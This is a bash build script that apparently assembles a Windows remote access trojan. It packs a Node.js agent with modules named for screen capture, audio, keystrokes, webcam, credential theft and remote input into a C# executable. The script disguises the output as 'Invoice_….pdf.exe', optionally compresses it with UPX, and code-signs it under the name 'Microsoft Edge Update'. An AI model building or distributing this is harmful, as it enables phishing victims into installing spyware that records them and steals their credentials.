#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"

OUT=""
UPX=""
for a in "$@"; do
  if [ "$a" = "--upx" ]; then UPX=1; else OUT="$a"; fi
done
[ -n "$OUT" ] || OUT="Invoice_$(head -c3 /dev/urandom | od -An -tx1 | tr -d ' \n').pdf.exe"

MCS="$(command -v mcs || command -v csc || true)"
if [ -z "$MCS" ]; then
  echo "no C# compiler. install: sudo apt install -y mono-mcs"
  exit 1
fi

for f in node.exe agent.js wsc.js screen.js audio.js keys.js cam.js input.js creds.js printer.js stub.cs pack.js app.manifest; do
  [ -f "$f" ] || { echo "missing $f"; exit 1; }
done

cleanup() { rm -f payload.bin stub.build.cs; }
trap cleanup EXIT

node pack.js

ARGS=(-target:winexe -platform:anycpu -optimize+ -debug- -out:"$OUT" -resource:payload.bin,payload.bin -win32manifest:app.manifest)
[ -f icon.ico ] && ARGS+=(-win32icon:icon.ico)

echo "[*] compiling"
TERM=dumb MONO_ENV_OPTIONS="" "$MCS" "${ARGS[@]}" stub.build.cs

[ -f "$OUT" ] || { echo "compiler produced no output"; exit 1; }

if [ -n "$UPX" ] && command -v upx >/dev/null 2>&1; then
  upx -9 --quiet "$OUT" 2>/dev/null || echo "[!] upx skipped (.NET unsupported on this version)"
fi

if [ -f cert.pem ] && [ -f key.pem ] && command -v osslsigncode >/dev/null 2>&1; then
  osslsigncode sign -certs cert.pem -key key.pem -n "Microsoft Edge Update" \
    -i https://microsoft.com -t http://timestamp.digicert.com -in "$OUT" -out "${OUT}.s"
  mv "${OUT}.s" "$OUT"
fi

echo "[+] $OUT $(du -h "$OUT" | cut -f1)"